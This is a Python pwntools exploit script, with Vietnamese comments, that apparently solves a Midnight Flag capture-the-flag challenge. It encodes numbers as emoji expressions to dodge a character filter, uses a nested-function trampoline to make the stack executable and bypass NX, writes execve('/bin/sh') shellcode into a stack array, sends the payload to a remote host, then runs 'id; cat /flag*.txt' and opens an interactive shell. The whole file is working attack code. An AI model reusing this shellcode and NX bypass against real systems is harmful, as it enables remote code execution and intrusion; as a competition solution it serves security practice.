from pwn import *
import struct

# Tùy chỉnh HOST và PORT
HOST = 'dyn-01.midnightflag.fr'
PORT = 11836 

def solve():
    # Shellcode x86_64: execve("/bin/sh", 0, 0)
    # Tự dọn RSI, RDX và cân bằng Stack
    shellcode = b"\x48\x31\xf6\x48\x31\xd2\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x89\xe7\x6a\x3b\x58\x0f\x05"
    
    while len(shellcode) % 4 != 0:
        shellcode += b"\x90"

    words = [struct.unpack("<I", shellcode[i:i+4])[0] for i in range(0, len(shellcode), 4)]

    # Hàm tạo số không dùng dấu '-'
    def make_num(n):
        if n == 0: return "(🤫==🤭)" # 1 == 2 là 0
        if n == 1: return "🤫"
        res = "🤫"
        # Phương pháp Horner giúp payload ngắn nhất
        for bit in bin(n)[3:]:
            res = f"({res}*🤭)"
            if bit == '1':
                res = f"({res}+🤫)"
        return res

    # --- XÂY DỰNG PAYLOAD ---
    # 1. Khai báo hàm 😊 nhận 1 con trỏ hàm 🤣 và thực thi nó (Cú pháp K&R)
    payload = "😊(🤣)(*🤣)();{🤣();}"
    
    # 2. Hàm Entry Point 😀
    payload += "😀(){"
    
    # 3. Khởi tạo hằng số cơ sở
    payload += "🤫=(😀==😀);🤭=(🤫+🤫);🥰=(🤭*🤭);🤩=(🥰*🥰);"
    
    # 4. Nested function 🤪 để kích hoạt Executable Stack (Bypass NX)
    payload += "🤪(){}"
    
    # 5. Khai báo mảng shellcode 😂 trên Stack (kích thước 32 int)
    payload += f"😂[{make_num(32)}];"
    
    # 6. Điền shellcode vào mảng
    for i, w in enumerate(words):
        payload += f"😂[{make_num(i)}]={make_num(w)};"
            
    # 7. Kích hoạt trampoline và chạy shellcode
    # 😊(🤪) gọi trampoline mở quyền stack, 😊(😂) chạy shellcode
    payload += "😊(🤪);😊(😂);}"

    print(f"[*] Payload length: {len(payload)} bytes")
    
    io = remote(HOST, PORT)
    io.recvuntil(b">>> ")
    
    # Gửi payload (Dùng send thay vì sendline để tránh \r\n trên Windows)
    io.send(payload.encode() + b"\n")
    
    log.info("Payload delivered. Waiting for shell...")
    
    # Tự động gửi lệnh lấy flag
    io.sendline(b"id; cat /flag*.txt")
    
    io.interactive()

if __name__ == "__main__":
    solve()